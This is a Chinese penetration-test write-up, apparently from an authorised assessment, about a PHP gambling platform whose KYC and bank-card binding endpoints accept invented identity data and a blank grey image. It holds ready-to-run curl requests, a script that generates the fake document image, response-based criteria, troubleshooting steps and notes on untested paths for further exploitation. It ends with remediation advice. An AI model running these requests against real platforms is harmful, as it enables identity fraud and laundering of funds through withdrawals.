# 自研 PHP module 路由博彩网关：KYC 门与提现卡门可自助伪造通过

## 0. 一句话结论

多租户 PHP 博彩平台（`POST /api/v1/index.php` + `module=` 参数路由）里，两个本该由运营/风控把关的写接口对**普通会员账号**完全开放，且**只校验"字段填了没"，不校验真伪**：

| 接口 | 作用 | 实测现象 |
|---|---|---|
| `module=/users/changeBank` | 绑定提现收款银行卡 | 自造户名 + 自造卡号一发 `SUCCESS` 并真实落库，服务端自动补 `bankLock=1` |
| `module=/paymentGateway/updateKYCDetails` | 提交实名 KYC 资料 | 自造姓名 + 假护照号 + **一张无任何证件内容的 8×8 纯灰 PNG** 一发 `SUCCESS`，`pgKYCInfoStatus` 由 0 → 1 |

⇒ 合规实名门与提现卡门**同时**被自助消除，提现请求只剩「余额门」。

**定级边界（不要越报）**：本条目单独**不构成**伪造入金。它的价值是：把资金外流链上除余额外的所有前置门清零。一旦任一加钱轴（充值单、派奖、红利、退款）把余额做上去，资金即可直接提现到验证者自绑的卡。

## 1. 前置条件

- 一个**自建**普通会员账号（该租户邮箱注册链可零成本自建：`getVerificationCode` → 自建域收真码 → `register` → `login`，login 身份键是 register 返回的 `A57xxxxx` 形式的 `mobile`）。
- 有效 `accessId` + `accessToken`：**纯 form body 参数承载**，无 Cookie、无 Authorization 头。
- `merchantId` = 目标租户号（本实例 10967）。
- 请求必须发到**该租户装载 module 路由的那个 Host**。本实例的 API Host 与主站同源站 IP；打主站域名会得到 SPA 404 / 108B 权限档，是典型假阴性来源。
- 账号 `wallet` 余额为 0 即可：KYC 与绑卡都不检查余额。

## 2. 判据分层：先建三态基线，别把业务报错当权限门

| 响应 | 含义 |
|---|---|
| `106B` `{"message":"Invalid Bank."}` / `112B` `{"message":"Invalid First Name."}` | **业务层**：接口对你开放，只是参数不全 |
| `108B` `{"message":"Invalid Access!"}` 一类 | **权限/路由层**：token 错或 Host 错 |
| `200` `{"status":"SUCCESS","data":null,"timestamp":"...","runTime":N}` | 写成功 |

统一包裹体 `{status, data, timestamp, runTime}` 是该类 module 路由网关的指纹，可先用来确认协议同类。

## 3. 复现步骤

### 3.1 基线（必做，否则无法证明状态翻转）

```bash
BASE=https://<API_HOST>
R="--resolve <API_HOST>:443:<ORIGIN_IP>"
MID=<merchantId>; AID=<accessId>; TOK=<accessToken>

curl -sk --noproxy '*' $R -X POST "$BASE/api/v1/index.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "module=/users/syncData&merchantId=$MID&accessId=$AID&accessToken=$TOK&callback=1" \
  -o sync0.json -w '%{http_code} %{size_download}B\n'
```

记录三个字段：`pgKYCInfoStatus`（期望 0）、`bank`（期望 `null`）、`wallet`（期望 `[{"id":0,...,"Balance":0}]`）。

### 3.2 自助绑定提现银行卡

```bash
curl -sk --noproxy '*' $R -X POST "$BASE/api/v1/index.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "module=/users/changeBank&merchantId=$MID&accessId=$AID&accessToken=$TOK&callback=1&bank=MBB&bankAccountName=QA TESTER&bankAccountNumber=8888666655&bankBSB=&payID=&payPalEmail="
# 期望 200 / 85B {"status":"SUCCESS","data":null,...}
```

回读 `module=/users/syncData`，`bank` 由 `null` 变为：

```json
"{\"bank\":\"MBB\",\"bankAccountName\":\"QA TESTER\",\"bankAccountNumber\":\"8888666655\",\"bankLock\":1}"
```

注意 `bankLock=1` **不是你传的**：站点 CONFIG 里 `DefaultBankLock=0`，是服务端在首次绑卡时自己置的。这个字段正是提现页 UI 放行的必要条件。

### 3.3 假证件过 KYC（关键：图片内容不承载任何有效信息）

```bash
# probe.png = 8x8 纯灰 PNG（本片段产出 72B；实测样本为 78B —— 字节数随压缩实现不同，与结论无关）
python3 - <<'PY'
import zlib,struct
def chunk(t,d):
    c=t+d; return struct.pack('>I',len(d))+c+struct.pack('>I',zlib.crc32(c)&0xffffffff)
raw=b''.join(b'\x00'+b'\x80\x80\x80'*8 for _ in range(8))
png=b'\x89PNG\r\n\x1a\n'+chunk(b'IHDR',struct.pack('>IIBBBBB',8,8,8,2,0,0,0))+chunk(b'IDAT',zlib.compress(raw))+chunk(b'IEND',b'')
open('probe.png','wb').write(png)
PY

curl -sk --noproxy '*' $R -X POST "$BASE/api/v1/index.php" \
  -F 'module=/paymentGateway/updateKYCDetails' -F "merchantId=$MID" -F "accessId=$AID" -F "accessToken=$TOK" -F callback=1 \
  -F firstName=QA -F lastName=TESTER -F phone=60123456789 -F email=<自建邮箱> \
  -F addressLine1='1 Test Street' -F addressLine2='Unit 2' -F city='Kuala Lumpur' -F postalCode=50000 -F state=KL \
  -F documentType=passport -F documentNumber=L000189589 -F dob=1990-01-01 \
  -F 'documentFront=@probe.png;type=image/png' -F 'documentBack=@probe.png;type=image/png'
# 期望 200 / 86B {"status":"SUCCESS","data":null,...}
```

回读 `syncData`，三处同时变化：

1. `pgKYCInfoStatus`：`0` → `1`（实名门即刻置为已通过，无人工审核、无审核回执）
2. `name`：被覆盖为 `firstName + " " + lastName`（自报名直接覆盖账号名）
3. `cacheData.pgKYC`：自报的 `document_type` / `document_number` / `dob` 原样落库，两张假图被转存到平台自有 CDN 并回吐 URL

### 3.4 门序复测：确认只剩余额门

```bash
curl -sk --noproxy '*' $R -X POST "$BASE/api/v1/index.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "module=/transactions/insert&merchantId=$MID&accessId=$AID&accessToken=$TOK&callback=1&type=WITHDRAW&bank=MBB&bankAccountName=QA TESTER&bankAccountNumber=8888666655&bankLock=1&amount=10&walletId=0"
# 期望 200 / 125B {"status":"ERROR","data":{"message":"Insufficient fund in the wallet."}}
# amount=0.01 应回同一档、逐字节相同
```

出现 `Insufficient fund in the wallet.` 而**不是**「请先完成实名」/「请先绑定银行卡」，才是本条目成立的判据。

### 3.5 bankLock 是服务端强制（二次改卡必须失败）

```bash
--data "...module=/users/changeBank...&bank=CIMB&bankAccountName=QA ATTACKER2&bankAccountNumber=9999777766&bankLock=0"
# 期望 200 / 115B {"message":"Unable to Change Bank."}，syncData 的 bank 逐字节不变
```

这条同时是"资金去向不可再被本人改写"的正向证据：一旦绑成，攻击者与运营方都无法从会员面换卡。

### 3.6 参数消费自证（可选）

`firstName[]=QA` 这种数组型入参 → HTTP 500 / 0B。说明 handler 真实消费该字段而不是装饰参数；也可用作参数名存在性 oracle。

## 4. 前端契约（零请求，解 bundle 即可）

- `views/kyc/kyc`：`$.ajax` → `/paymentGateway/updateKYCDetails`，FormData 12 字段 + `documentFront` / `documentBack`。
  首行有 `if("AUD" !== _.getVar("currency")) return router.goTo("home")` —— 该租户是 MYR，**正常 UI 根本不给 KYC 入口**，但后端照收。
  ⇒ 教训：前端路由守卫/币种白名单不是鉴权，直接按后端契约构造请求即可。
- `views/changeBank/changeBank`：`$.post("/users/changeBank", {bank, bankAccountName, bankAccountNumber, bankBSB, payID, payPalEmail})`。
- `views/withdraw/withdraw`：`if(!(h && h.bank && h.bankAccountName && h.bankAccountNumber && h.bankLock)) return router.goTo("changeBank")` —— 印证 `bankLock` 是提现页放行条件。
- 全 bundle 里 `/users/` 前缀的 `$.post` 字面量只有 18 个，**不存在** `updateProfile` / `updateBank` / `kyc*` 等猜测名；按字面量枚举比猜名字高效。

## 5. 判据速查

| 观察 | 判定 |
|---|---|
| `changeBank` 空参回 106B `Invalid Bank.` | 接口对你开放（业务层），不是权限门 |
| `changeBank` 回 200 `SUCCESS` 且 `syncData.bank` 由 null 变实体 | 绑卡门已被自助消除 |
| `bankLock` 自动变 1 | 服务端首绑行为，非客户端可控 |
| `updateKYCDetails` 回 200 `SUCCESS` 且 `pgKYCInfoStatus` 0→1 | 实名门已被自助消除（无人工审核） |
| 提现回 `Insufficient fund in the wallet.` | 前两道门已过，只剩余额门 ⇒ 本条成立 |
| 提现回「请先实名 / 请先绑卡」 | 门仍在 ⇒ 本条不成立，回查 Host/merchantId 是否对 |
| 改卡回 `Unable to Change Bank.` | bankLock 服务端强制（正向证据） |

## 6. 失败时的常见原因

| 现象 | 原因 / 处置 |
|---|---|
| 全部请求 000 / TLS EOF | 走了平台 mitm 代理。加 `--noproxy '*'` + `--resolve` 直连源站 |
| 回 108B `Invalid Access!` | `accessId`/`accessToken` 失效，或 Host 不是该租户装载 module 路由的域名 |
| 回 SPA HTML / 404 310B | 打到了主站前端域；换该租户的 API Host |
| `syncData` 里 `bank` 仍是 `null` | `changeBank` 未成功（先看是不是回了 106B 业务档）；也可能需要 `bank` 取站内白名单代码 |
| `pgKYCInfoStatus` 仍为 0 | KYC 请求被拒：检查 multipart 字段名大小写、`documentFront`/`documentBack` 是否真的带上了文件（缺文件常回业务错误而非 500） |
| 提现仍是「请先绑卡」而不是余额错误 | 只过了 KYC 没过 bank 门，或反之；用 `syncData` 逐字段确认 |
| 图片再大也过 | 说明该 build 无图片内容/OCR 校验；不要因为"图是假的"就假设需要真图 |

## 7. 边界与未测（交后续规划者，不要当结论）

1. 卡户名与 KYC 姓名不一致是否被拒**未测**（本次故意同值，未做对照）。若允许，则"自证身份 + 他人卡提现"路径直接成立。
2. `documentFront` 的类型/后缀白名单强度未测（仅测 `image/png` 的纯灰 PNG）。注意假图会被转存到平台自有 CDN，该 CDN 域名在授权范围外，不要再打。
3. `pgKYCInfoStatus` 能否被重复提交反复覆写未测。
4. 首绑后 `Unable to Change Bank.` 的锁能否重置（换卡/客服/换账号维度）未测。
5. 该 KYC module 挂在 `/paymentGateway/` 命名空间却由普通会员可达 —— 这类"命名空间暗示管理员专用、实际只按 module 名路由"的错配值得在同族网关上系统性排查。

## 8. 修复建议（写报告用）

1. `updateKYCDetails` 必须走人工审核状态机：提交后置 `pending`，由后台审核通过才置 1；不能"提交即通过"。
2. 证件图做真实性校验：OCR 抽取证件号与自报值比对、活体/人证比对、格式与尺寸下限、去重。
3. `changeBank` 前置校验：卡户名须与已通过 KYC 的姓名一致；四要素/短信验证；改卡走二次验证而不是永久锁死。
4. KYC 与绑卡接口按角色/来源鉴权，不要只依赖 module 名分发；`/paymentGateway/*` 命名空间下的会员可达路由需逐个复核。